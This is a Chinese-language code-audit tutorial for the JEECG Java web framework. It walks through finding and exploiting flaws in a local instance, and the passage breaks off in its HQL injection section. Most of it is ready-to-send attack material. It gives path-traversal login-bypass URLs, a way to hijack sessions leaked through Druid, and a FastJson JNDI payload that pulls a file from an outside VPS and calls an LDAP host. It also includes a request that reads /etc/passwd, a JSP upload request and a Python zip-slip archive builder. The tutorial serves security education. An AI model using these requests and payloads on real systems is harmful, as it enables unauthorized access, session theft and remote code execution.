---
title: "白盒漏洞挖掘"
slug: rwwnabg99n13k3zu
doc_id: 281650318
category: "代码审计"
path: "代码审计 / 开源项目审计 / JEECG"
created: 2026-08-17 05:47
updated: 2026-08-27 11:41
words: 24274
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/rwwnabg99n13k3zu
---
# 0x01 前言
```plain
在通过前面几个小章节的学习
我们已经知道这套源码是SpringMVC+JSP这种模式
也知道了这套源码的代码结构、路由规则,已经算入门了
本章节就可以开始进行代码审计的入门学习
在学习完毕以后,读者们也会发现这种审计思路,是可以比较通用,可复制的
```

# 0x02 审计项目配置文件
## 0x02.1 概述
```plain
请记住,在代码审计中,所有的配置文件都是值得一读的,只有理解了所有的配置,才可以挖出别人挖不到的漏洞

如果是未编译前的jeecg源码,它的配置文件一般在如下地址查找:
文件路径-1: ./jeecg/src/main/webapp/WEB-INF/
文件路径-2: ./jeecg/src/main/resources/

如果是未编译后的jeecg源码,它的配置文件一般在如下地址查找:
文件路径-1: ./apache-tomcat-x/webapps/jeecg_war/WEB-INF/
文件路径-2: ./apache-tomcat-x/webapps/jeecg_war/WEB-INF/classes(resources的内容在这)
```

```plain
在企业中一个项目的命名程序员们一般都会遵循一些命名规则,方便入门
在不同的项目中,可能命名会有一定程度的变化,但是大致命名会遵循如下规则

常⻅的配置文件命名(文件/文件夹都有可能带这些关键字):
web.xml:
web项目的配置文件,一般的web工程都会用到web.xml来加载配置
如: 配置Listener、Filter、Servlet/注册SpringMVC的DispatcherServlet(前端控制器)等...

spring-mvc.xml/DispatcherServlet.xml:
DispatcherServlet的配置文件,其中包含了Spring MVC框架的核心配置
如:控制器映射、视图解析器、处理器映射、异常解析器等...

applicationContext.xml:
应用程序上下文的配置文件,其中包含了Spring框架的核心配置
如: 数据源、事务管理、AOP、Security、缓存等...

spring-security.xml:
安全配置文件,其中包含了安全相关的配置
如: 用户认证、访问控制、角色管理等...

log.xml:
日志配置文件,其中包含了日志输出的配置信息
如: 输出格式、输出目的地等...
```

## 0x02.2 通读web.xml
```plain
文件路径: ./jeecg/src/main/webapp/WEB-INF/web.xml

在审计的时候web.xml是必看的
通过这个web.xml,可以了解这个项目初始化的配置信息
比如:
<context-param>...</context-param>
<listener>...</listener>
<filter>...</filter>、<filter-mapping>...</filter-mapping>
<servlet>...</servlet>、<servlet-mapping>...</servlet-mapping>
welcome页面
等...

看这个web.xml主要的就是看filter(过滤器)与Servlet
看filter(过滤器)是为了知道,站点是否有什么全局过滤或是做了权限控制,是否可以进行绕过
看Servlet是为了知道,站点目前对外的服务有那些,例如:引入了SpringMVC那么就可以直接去审计这些接口
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675171406456-1b459374-ce78-478e-9095-4d7584152101.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675172017939-69c2c35c-eb8f-486b-aed6-a82697919bc2.png)

## 0x02.3 通读spring-mvc.xml
### 0x02.3.1 概述
```plain
文件路径: ./jeecg/src/main/resources/spring-mvc.xml

在审计的时候如果项目引入了SpringMVC那么spring-mvc.xml也是必看的
spring-mvc.xml是SpringMVC的配置文件
spring-mvc.xml文件通常用于加载,控制器类controller的配置,视图VIEW的配置,开启注解,注册拦截器

看这个spring-mvc.xml主要的就是看Interceptor(拦截器)
看Interceptor(拦截器)是为了知道,站点是否有什么全局过滤或是做了权限控制,是否可以进行绕过
```

### 0x02.3.2 拦截器绕过过程
#### 0x02.3.2.1 概述
```plain
通过下面这张图,可以看得出来该项目的SpringMVC有三个Interceptor(拦截器)

分别是:
字符集拦截器: ./jeecg/src/main/java/org/jeecgframework/core/interceptors/EncodingInterceptor.java
JWT Token校验拦截器: ./jeecg/src/main/java/org/jeecgframework/jwt/aop/RestAuthTokenInterceptor.java
登录权限拦截器: ./jeecg/src/main/java/org/jeecgframework/core/interceptors/AuthInterceptor.java

所以下一步就是读一遍这三个拦截器,查看是否可以绕过登录访问各个接口
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675176146267-d7b401f9-5007-4120-9a77-4379bccc46fc.png)

#### 0x02.3.2.2 字符集拦截器
```plain
字符集拦截器路径: ./jeecg/src/main/java/org/jeecgframework/core/interceptors/EncodingInterceptor.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675178220101-e1ac284c-f891-4eab-b935-df9dd07ea5bf.png)

#### 0x02.3.2.3 JWT Token校验拦截器
```plain
JWT Token校验拦截器路径: ./jeecg/src/main/java/org/jeecgframework/jwt/aop/RestAuthTokenInterceptor.java

先打开路径: ./jeecg/src/main/resources/spring-mvc.xml
看一下这个RestAuthTokenInterceptor拦截器的配置
默认赋值了两个变量,分别是excludeUrls与excludeContainUrls,类型都是List
excludeUrls变量的类型为List,值默认只有一个“/rest/v2/api-docs”
excludeContainUrls变量的类型为List,值默认只有一个“/rest/tokens”
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675178601440-eb236d5d-534d-4643-9ce9-a2d4f40c0461.png)

```plain
看到下图,一共有三个判断条件,满足任意一个判断条件都可以返回“true”,绕过这个拦截器
所以现在要做的就是尝试绕过这个拦截器

requestPath = 当前请求路径
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675178974049-4181228c-642d-4411-a698-d63a8a8148a8.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675179498991-cc5725f6-3faf-480d-8cba-48586dca5808.png)

```plain
首先是第一个判断:
requestPath.indexOf("/rest/")==-1

只要requestPath变量不出现“/rest/”这个关键字该条件就返回“true”,然后退出该拦截器
例如:
“requestPath = /abc/def.do”,会为true,然后退出该拦截器
“requestPath = /rest/def.do”,会为false,轮到第二个判断进行判断
这个判断条件,以requestPath变量为主,requestPath变量外部可控,有操作空间,可以记录下来
```

```plain
然后是第二个判断:
excludeUrls.contains(requestPath)

excludeUrls变量的类型为List,值默认只有一个“/rest/v2/api-docs”

List集合中contains()方法,用于判断集合中是否包含指定的元素

固定死路径了,只有requestPath变量等于“/rest/v2/api-docs”才返回“true”,然后退出该拦截器
没有操作空间,忽略这个判断
```

```plain
最后是第三个判断:
moHuContain(excludeContainUrls, requestPath)

excludeContainUrls变量的类型为List,值默认只有一个“/rest/tokens”

moHuContain()方法代码如下:
private boolean moHuContain(List<String> list,String key){
  for(String str : list){
    if(key.contains(str)){
        return true;
    }
  }
  return false;
}

String类中的contains()方法,用于判断指定内容中是否包含括号中的内容

moHuContain()方法会遍历List参数一
然后将这个String依次调用contains()方法
简单的说只要requestPath变量里面带有“/rest/tokens”就会为“true”,然后退出该拦截器

例如:
“requestPath = /rest/tokens/a.do”,会为true,然后退出该拦截器
“requestPath = /rest/tokens/../../b.do”,会为true,然后退出该拦截器
“requestPath = /aa/../rest/tokens/../../c.do”,会为true,然后退出该拦截器
这个判断条件,以requestPath变量为主,requestPath变量外部可控,有操作空间,可以记录下来
```



```plain
总结:
想要绕过这个RestAuthTokenInterceptor拦截器
方法一(requestPath变量不出现“/rest”这个关键字):
requestPath = /abc/def.do

方法二(requestPath变量一直带“/rest/tokens”这个关键字):
requestPath = /rest/tokens/a.do
requestPath = /rest/tokens/../../b.do
requestPath = /aa/../rest/tokens/../../c.do

两个方法中选择一个就可以绕过这个拦截器
```

#### 0x02.3.2.4 登录权限拦截器
```plain
登录权限拦截器路径: ./jeecg/src/main/java/org/jeecgframework/core/interceptors/AuthInterceptor.java

先打开路径: ./jeecg/src/main/resources/spring-mvc.xml
看一下这个AuthInterceptor拦截器的配置
默认赋值了两个变量,分别是excludeUrls与excludeContainUrls,类型都是List
excludeUrls变量的类型为List,值默认很多,但是不重要,不用理
excludeContainUrls变量的类型为List,值默认有两个,“toLogin.do”与“rest/”
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675215361983-260a3add-3cc9-443b-a040-9428d595edda.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675184789018-3431a6ab-b879-4241-8c31-7be53a28f80f.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675184819618-d8e930e9-baa7-4b6a-941b-f58512f18c69.png)

```plain
判断条件:
moHuContain(excludeContainUrls, requestPath)

excludeContainUrls变量的类型为List,值默认有两个,“toLogin.do”与“rest/”

moHuContain()方法代码如下:
private boolean moHuContain(List<String> list,String key){
  for(String str : list){
    if(key.contains(str)){
        return true;
    }
  }
  return false;
}

String类中的contains()方法,用于判断指定内容中是否包含括号中的内容

moHuContain()方法会遍历List参数一
然后将这个String依次调用contains()方法
简单的说只要requestPath变量里面带有“toLogin.do”或“rest/”就会为“true”,然后退出该拦截器

例如:
“requestPath = /toLogin.do/a.do”,会为true,然后退出该拦截器
“requestPath = /toLogin.do/../b.do”,会为true,然后退出该拦截器
“requestPath = /aa/../toLogin.do/../c.do”,会为true,然后退出该拦截器
“requestPath = /rest/tokens/a.do”,会为true,然后退出该拦截器
“requestPath = /rest/tokens/../../b.do”,会为true,然后退出该拦截器
“requestPath = /aa/../rest/tokens/../../c.do”,会为true,然后退出该拦截器
这个判断条件,以requestPath变量为主,requestPath变量外部可控,有操作空间,可以记录下来
```

#### 0x02.3.2.5 小结
```plain
最终结合RestAuthTokenInterceptor拦截器与AuthInterceptor拦截器
得出结论可以绕过登录访问各位接口
只需要requestPath变量带了“/toLogin.do”或是“/rest/tokens”,在配合“../”构造出新路由即可

比如BurpSuite中访问:
http://127.0.0.1:8088/jeecg_war/toLogin.do/../控制器.do?方法
http://127.0.0.1:8088/jeecg_war/rest/tokens/../../控制器/方法.do
这两种方式都可以

也就是说,这个系统所有的接口,现在都可以不用登录,绕过权限判断进行访问
```

```plain
如果对于“../”绕过权限验证不理解的可以访问如下文章,进行学习
路径: Java安全慢游记->后记章-Java 杂项->JavaWeb中Tomcat的URL解析差异性学习
链接: https://www.yuque.com/pmiaowu/gpy1q8/lga5un
```

### 0x02.3.3 拦截器绕过测试
```plain
例如现在要访问后台的用户列表接口
正常默认访问是会302跳转的,但是构造权限绕过的路由就可以绕过登录正常访问
```



```plain
正常默认访问会302跳转:
http://127.0.0.1:8088/jeecg_war/userController.do?datagrid&field=id,userKey,userName,password
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675186166093-2f5a6c25-f88a-4030-a77f-d4c05274b402.png)

```plain
构造权限绕过的路由:
http://127.0.0.1:8088/jeecg_war/rest/tokens/../../userController.do?datagrid&field=id,userKey,userName,password
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675186202492-082ea399-f9af-49b7-b0ca-c63d020c84b8.png)

# 0x03 审计项目第三方组件
## 0x03.1 概述
```plain
开发人员在开发应用程序时可能会引用第三方的组件,这些组件可能被报出过安全漏洞
但是使用者由于种种原因没有及时升级或是第三方组件配置不当,因此可能导致存在历史遗留的问题
```

```plain
第一步是要获取项目引入的全部jar包,如果对这一方面的知识还是不理解的可以访问如下文章,进行学习
文章路径: Java安全慢游记->Java 代码审计入门->Java代码审计-JEECG->JEECG-路由规则
文章里面: 解决-jar包内容搜索问题->获取项目jar包
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/qz6cmo19gvt2ofi4
```

```plain
如果还不会搜索第三方组件的漏洞,可以访问如下文章,进行学习
文章路径: Java安全慢游记->Java Web常见漏洞->其它问题->使用了低版本的组件
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/nhofcr
```

## 0x03.2 审计策略
```plain
在代码审计前如果有pom.xml文件,可优先查看pom.xml文件
没有的话就直接通过jar文件进行,比对分析是否出现了漏洞组件
分析开发人员所使用的应用程序版本,查看是否具有存在漏洞的版本
并查看其具体调用位置,看看是否能够组合成相关漏洞
```

## 0x03.3 Druid未授权访问
### 0x03.3.1 漏洞挖掘
```plain
打开: ./jeecg/pom.xml
发现有引入Druid这个第三方组件

注意:
实战中可以直接去该项目的lib目录,查看是否有引入这个jar包即可
jar包名称: druid-x.x.x.jar
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679277059418-2953023f-2787-40d6-987b-a8502a67c76f.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675307408035-2b914170-0bbc-4f11-b2c2-454c3ccf3492.png)

```plain
需要明确一点的是Druid本身是不存在漏洞的
Druid未授权访问是因为开发者配置问题导致的
所以这里要确定一下该项目的开发者是否有开启Druid监控页面
如果开启了Druid监控页面,是否有添加用户名密码登录
如果添加了用户名密码登录,账号密码是不是每套系统都是通用的
```

```plain
打开: ./jeecg/src/main/webapp/WEB-INF/web.xml
固定搜索: com.alibaba.druid.support.http.StatViewServlet
如果在web.xml中找到了这个类,说明开启了Druid监控页面
然后在查看这个<servlet>...</servlet>是否有设置账号密码,如果没有那就可以直接访问
```

```plain
如下图看起来是开启了Druid监控页面,并且没有设置账号密码登录
访问的路由是: /webpage/system/druid/*
Druid首页: http://127.0.0.1:8088/jeecg_war/webpage/system/druid/index.html
Druid-Session监控-前端页面: http://127.0.0.1:8088/jeecg_war/webpage/system/druid/websession.html

Druid未授权一般都是直接看“Session监控”这个功能
这里泄露的主要是用户的session,不管是登陆成功的,没登陆成功的,还是失效的都会储存在这里
所以可以获取这些session去替换站点的session,查看是否可以登录
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675323287215-90e28b47-f5e0-498e-b750-8de4bfd9133e.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675308177448-24c76e79-2c27-4e00-bd50-bc032157d00d.png)

### 0x03.3.2 漏洞测试
```plain
Druid-Session监控-前端页面:
http://127.0.0.1:8088/jeecg_war/webpage/system/druid/websession.html

Druid-Session监控-api接口:
http://127.0.0.1:8088/jeecg_war/webpage/system/druid/websession.json?orderBy=&orderType=asc&page=1&perPageCount=1000000

把该接口泄漏的全部SESSIONID每个都替换一次JEECG的JSESSIONID
然后访问一个要登录才能访问的接口,如果正常出数据了,说明该JSESSIONID还没过期,还在登录状态
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675309040009-ad21baca-c455-4baf-93fb-56c05bfc4cbd.png)

```plain
正常默认访问会302跳转:
GET /jeecg_war/userController.do?datagrid&field=id,userKey,userName,password HTTP/1.1
Host: 127.0.0.1:8088
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: JSESSIONID=1
Connection: close
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675309106541-8999cc8d-fb78-4e56-bfe0-db2ee093862b.png)

```plain
替换Druid-Session监控泄漏的SESSIONID正常登录了:
GET /jeecg_war/userController.do?datagrid&field=id,userKey,userName,password HTTP/1.1
Host: 127.0.0.1:8088
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: JSESSIONID=3F1BD83D288CF90966EB6066B84C67FC
Connection: close
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675309349967-637dc833-7f2f-4dd7-88b4-29cc6e0ba081.png)

## 0x03.4 FastJson反序列化
### 0x03.4.1 漏洞挖掘
```plain
打开: ./jeecg/pom.xml
发现有引入FastJson这个第三方组件

注意:
实战中可以直接去该项目的lib目录,查看是否有引入这个jar包即可
jar包名称: fastjson-x.x.x.jar
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679277215247-65682997-518d-48fd-aea5-753680404c73.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675322232071-736a891b-c601-4517-8fd0-543ee5bbe035.png)

```plain
fastjson-1.2.31这个版本有反序列化漏洞
固定搜索: JSON.parseObject 与 JSONObject.parseObject
然后查看是否外部可控,如果可控那就有反序列化漏洞
```

```plain
如下图,一共有六处调用,就从这个HttpRequest.java入手了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675323711305-f3417a4c-5080-496d-9710-a15dd4d8235a.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/core/util/HttpRequest.java
进入HttpRequest.java以后搜索JSONObject.parseObject就行
然后查看JSONObject.parseObject()方法的输入是否外部可控就行
如下图通过搜索发现共有两个方法,分别是sendGet()与sendPost(),并且都外部可控
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675324992596-e62d0a18-8f80-4d0c-b26b-444c9a1ecc92.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675325088121-5f21f94b-6eca-4d31-a740-b791fedeaa95.png)

```plain
然后在通过搜索功能查看一下谁调用了HttpRequest类的sendGet()或是sendPost()方法
接着判断一下url是否外部可控,如果外部可控,那就说明可以通过FastJson组件进行反序列化漏洞

搜索: HttpRequest.sendGet 或 HttpRequest.sendPost
这里就简单点搜索: HttpRequest.send

如下图发现共四处调用,这里就只分析JeecgFormDemoController.java这个文件了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675477348377-b7720a5f-8588-4041-ad4f-0c3ca770401c.png)

```plain
文件路径: ./jeecg/src/main/java/com/jeecg/demo/controller/JeecgFormDemoController.java
漏洞方法: testInterface
漏洞参数: request.getParameter("serverUrl")
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675326621919-b8f88b43-42c6-4ddb-8f61-41de3aad33e8.png)

```plain
触发过程:
JeecgFormDemoController.interfaceTest()
    HttpRequest.sendGet()
        JSONObject.parseObject()
```

```plain
漏洞利用要解决的问题:
问题一:
spring-mvc.xml中RestAuthTokenInterceptor与AuthInterceptor拦截器规定了
除了excludeUrls与excludeContainUrls里面的路由不需要登录,其它的路由默认都是要登录的
解决方案:
利用 “Druid未授权访问绕过登录” 或是 “toLogin.do/../” 或是 “rest/tokens/../../” 绕过登录

问题二:
需要在外网准备一个1.txt,里面存放着FastJson的POC
POC:
{
    "name": {
        "@type": "java.lang.Class",
        "val": "com.sun.rowset.JdbcRowSetImpl"
    },
    "x": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://jndi-url/xxx",
        "autoCommit": true
    }
}

最终构造出来的漏洞数据包:
GET /jeecg_war/rest/tokens/../../jeecgFormDemoController.do?interfaceTest&serverUrl=http://vps-ip/1.txt&requestMethod=GET HTTP/1.1
Host: 127.0.0.1:8088
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: close
```

### 0x03.4.2 漏洞测试
```plain
这里就不具体利用了,只通过DNSLOG证明存在FastJson反序列化漏洞

如果对JNDI的攻击利用还不理解的可以访问如下文章,进行学习
文章路径: Java安全慢游记->Java 安全基础->Java JNDI->Java JNDI的攻击利用-浅谈
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/hkeg5q
```



```plain
第一步:
通过http://dnslog.cn/获取一个临时的DNSLOG域名
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675330451202-b93e49ae-6eab-4dfc-ad59-b8ede8396712.png)

```plain
第二步:
制作恶意外网恶意文件:
外网vps-ip: 192.168.24.134
外网开放端口: 80
恶意文件: 1.txt
1.txt内容:
{
    "name": {
        "@type": "java.lang.Class",
        "val": "com.sun.rowset.JdbcRowSetImpl"
    },
    "x": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://test123.xy8225.dnslog.cn/xxx",
        "autoCommit": true
    }
}
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675330534869-c39ae5b0-73fe-43dc-9451-a4703b8a7e91.png)

```plain
第三步-测试FastJson漏洞:
GET /jeecg_war/rest/tokens/../../jeecgFormDemoController.do?interfaceTest&serverUrl=http://192.168.24.134/1.txt&requestMethod=GET HTTP/1.1
Host: 127.0.0.1:8088
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: close
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675330701536-496611cb-e0a0-4435-80ea-d8f4009a08a8.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675330759860-7c45b0c9-0b10-4866-b278-455e4b31f8e1.png)

# 0x04 快速审计
## 0x04.1 概述
```plain
在代码审计时,很多时候是可以有一定套路的

常规审计方式: 各种配置文件加代码一行行的看,边看边挖
缺点: 审计的比较慢,花费时间较长
优点: 容易挖掘隐藏较深的漏洞(例如:配合历史框架漏洞+业务小问题,组合成rce)

快速审计方式: 搜索污点跟踪类/方法,然后判断是否有过滤,是否外部可控
缺点: 容易漏掉需要细节才能挖到的漏洞
优点: 审计比较快,容易挖掘出一些明面上的漏洞

这两种方法的选择就看自己了
作者一般都是先对这套源码进行信息收集,然后在进行下一步
如果是成熟的开源代码(常打补丁的)就各种配置文件加代码配合补丁一行行的看
如果是非开源代码的那就搜索污点跟踪类/方法,尝试进行快速的代码审计
```

## 0x04.2 注意项
```plain
注意项:
spring-mvc.xml中RestAuthTokenInterceptor与AuthInterceptor拦截器规定了
除了excludeUrls与excludeContainUrls里面的路由不需要登录,其它的路由默认都是要登录的

解决方案:
利用 “Druid未授权访问绕过登录” 或是 “toLogin.do/../” 或是 “rest/tokens/../../” 绕过登录
```

```plain
在前期的时候,可以通过,搜索污点跟踪类/方法,快速找出明面上的漏洞

可以访问如下文章,学习常见的污点跟踪类/方法(本文中用到的):

文章路径: Java安全慢游记->Java Web常见漏洞->常见漏洞->任意文件读/写/删除/复制/移动/遍历
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/rlgg9s

文章路径: Java安全慢游记->Java Web常见漏洞->常见漏洞->Zip解压问题
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/bliue3

文章路径: Java安全慢游记->Java Web常见漏洞->常见漏洞->SQL注入
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/fv8gn5
```

## 0x04.3 任意文件下载(jar包里的)
### 0x04.3.1 漏洞挖掘
```plain
搜索: new FileInputStream(
可以看到一共有二十一处匹配,涉及十六个文件
这里就只分析ImController.java这个在包里面的文件了
这里通过下图的标记可以得出ImController.java在jeecg-p3-biz-chat-1.0.5.jar中
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675406222278-472a7def-b18f-4722-9aa5-cf8a7b7253dc.png)

```plain
可以根据包名去Libraries(外部库)里面找到jeecg-p3-biz-chat-1.0.5.jar里面的ImController.java
文件路径: ./Libraries(外部库)路径/jeecg-p3-biz-chat-1.0.5.jar!/com/jeecg/chat/web/ImController.class
漏洞方法: getImgByurl
漏洞参数: request.getParameter("dbPath")
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675407682956-d6b51bc5-f1df-4413-bad1-e34b9ee25a04.png)

```plain
看的出来没有过滤直接利用就行
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675407970578-6e6d063e-4c4c-4faa-b268-a8e0d540e408.png)

```plain
打开: ./jeecg/src/main/resources/spring-mvc.xml
搜索: chat/imController/showOrDownByurl
可以明确看得到,在不需要登录的路由里面它,所以这个接口无需登录就可以访问
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675415037773-70e6ad48-2683-4489-83e1-e3d0428602d9.png)

### 0x04.3.2 漏洞测试
```plain
漏洞数据包:
GET /jeecg_war/chat/imController/showOrDownByurl.do?dbPath=/../../../../../../../../etc/passwd HTTP/1.1
Accept: */*
Host: 127.0.0.1:8088
Accept-Encoding: gzip, deflate
Connection: close
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675414036865-48c64e2d-9304-42b5-9d8c-25901d36818d.png)

## 0x04.4 任意文件上传(源码里的)
### 0x04.4.1 漏洞挖掘
```plain
搜索: FileCopyUtils.copy(
可以看到一共有十五处匹配,涉及十个文件
这里就只分析CgUploadController.java这个文件了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675415723865-72d44ff1-11ac-4583-acb3-05938e69bfb8.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/web/cgform/controller/upload/CgUploadController.java
问题方法: write2Disk
所以寻找一下谁调用了这个方法,然后查看是否有过滤就可以了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675415952809-5e91e794-383b-4329-aacc-376c38ebe9a2.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/web/cgform/controller/upload/CgUploadController.java
问题方法: ajaxSaveFile
问题参数: request.getFileMap()

很明显没有过滤,所以是个很传统的任意文件上传漏洞
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675416462379-0562d2f1-22cc-4d47-b177-4f5ec4c9a1b2.png)

### 0x04.4.2 漏洞测试
```plain
漏洞数据包:
POST /jeecg_war/toLogin.do/../cgUploadController.do?ajaxSaveFile HTTP/1.1
Accept: */*
Host: 127.0.0.1:8088
Accept-Encoding: gzip, deflate
Connection: close
Content-Type: multipart/form-data; boundary=--------------------------668428202690761213939413
Content-Length: 230

----------------------------668428202690761213939413
Content-Disposition: form-data; name="file"; filename="111.jsp"
Content-Type: image/png

<% out.println("test123");%>
----------------------------668428202690761213939413--
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675416650063-5a571043-26f0-42fa-9b0f-1ad82d007c70.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675416672369-8952c4aa-f09b-47f9-b34a-90f5822a4d33.png)

## 0x04.5 Zip解压问题(源码里的)
### 0x04.5.1 漏洞挖掘
```plain
搜索: org.apache.tools.zip.ZipEntry
可以看到一共有两处匹配,涉及两个文件
这里就只分析MigrateForm.java这个文件了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675417618177-6eed6125-310e-41bb-b77f-762f63757dbc.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/web/cgform/service/migrate/MigrateForm.java
问题方法: unzip
通过查看这个方法的代码,它没有对文件内容做限制
寻找一下谁调用了这个方法,然后解压的zip是否外部可控即可
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675419459812-41f4a3b7-92ef-4418-922c-4eec2a73f891.png)

```plain
搜索: MigrateForm.unzip
可以看到一共有一处匹配,涉及一个文件
跟进这个CgformSqlController.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675419630433-f48d4a23-1d99-49ec-86c2-8faeeee89616.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/web/cgform/controller/build/CgformSqlController.java
问题方法: doMigrateIn
问题参数: Map<String, MultipartFile> fileMap = multipartRequest.getFileMap();

也没有做过滤,所以可以利用Zip解压功能将文件解压到任意地方
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675420286952-4fe6e2c5-53cc-43b0-a31f-c310e6685f30.png)

### 0x04.5.2 恶意压缩包制作
```plain
先准备两个文件,等一下需要使用它压缩进入恶意压缩包
文件名: 1.jsp 内容: <% out.println("111111");%>
文件名: 2.jsp 内容: <% out.println("222222");%>
```

```python
# 版本: Python 3.8.2
# python文件名: 1.py
# 执行命令: python3 1.py
# 执行完毕以后该文件的根目录就会生成一个test.zip
import zipfile
zf = zipfile.ZipFile('test.zip', 'w')

fname1 = '1.jsp'
zf.write(fname1, '../../1.jsp')

fname2 = "2.jsp"
zf.write(fname2, '2.jsp')

print("ok")
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675420963149-f54de681-63c1-4ea2-ae83-0ae5fe7c61ef.png)

### 0x04.5.3 漏洞测试
```plain
漏洞数据包
POST /jeecg_war/toLogin.do/../cgformSqlController.do?doMigrateIn HTTP/1.1
Accept: */*
Host: 127.0.0.1:8088
Accept-Encoding: gzip, deflate
Connection: close
Content-Type: multipart/form-data; boundary=--------------------------368326910144706987879026
Content-Length: 210

----------------------------368326910144706987879026
Content-Disposition: form-data; name="file"; filename="test.zip"
Content-Type: image/png

ZipData
----------------------------368326910144706987879026--
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675421054502-964b1600-3040-42c0-8ac9-c4d33b031769.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675421100390-26dcfd5c-3af9-48ed-bef3-c6ab53fb6fc0.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675421298832-9414ee93-bc47-4819-a8c6-35aa0240f17d.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675421356838-709b8dcb-d87f-4d73-a7f6-5af2377381ea.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1675421365522-94c4a4b1-0a12-4eaa-9cbd-a2ec64b898c4.png)

## 0x04.6 SQL注入-Hibernate-HQL
### 0x04.6.1 概述
```plain
挖掘SQL注入漏洞的话,可以先确定该系统使用什么ORM框架对数据库进行操作
ORM是Object Relational Mapping的缩写,翻译为“对象关系映射”框架
确定ORM框架以后就可以通过污点跟踪类/方法快速挖掘到SQL注入漏洞了
```

```plain
打开: ./jeecg/pom.xml
发现有引入hibernate这个第三方组件ORM框架

注意:
实战中正常情况下是没有pom.xml这个文件的,直接去该项目的lib目录,查看是否有引入这个jar包即可
jar包名称: hibernate-core-x.x.x.x.jar
```

```plain
这里提供两个漏洞挖掘思路,可以看看那个适合自己,以后使用那个思路进行挖掘就行
```

### 0x04.6.2 漏洞挖掘思路一
```plain
搜索: org.hibernate.Session;
可以看到一共有六处匹配,涉及六个文件
跟进GenericBaseCommonDao.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679281418375-2836cbc6-8f90-4d1b-95de-196221d1266a.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/core/common/dao/impl/GenericBaseCommonDao.java
问题方法: findHql
通过查看这个方法的代码,发现它调用了createQuery(...)
而这个createQuery(...)方法,如果是字符串拼接并且外部可控的话,那么就会产生SQL注入漏洞

但是因为该类使用了abstract关键字所以它是一个抽象类
所以下一步就是查看那个类使用extends关键字,进行继承
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679281671144-f0104e08-d05e-44e4-b302-3c236a017815.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679279439899-5c7c0755-3346-4ba4-91f6-0f00f86727e3.png)

```plain
搜索: extends GenericBaseCommonDao
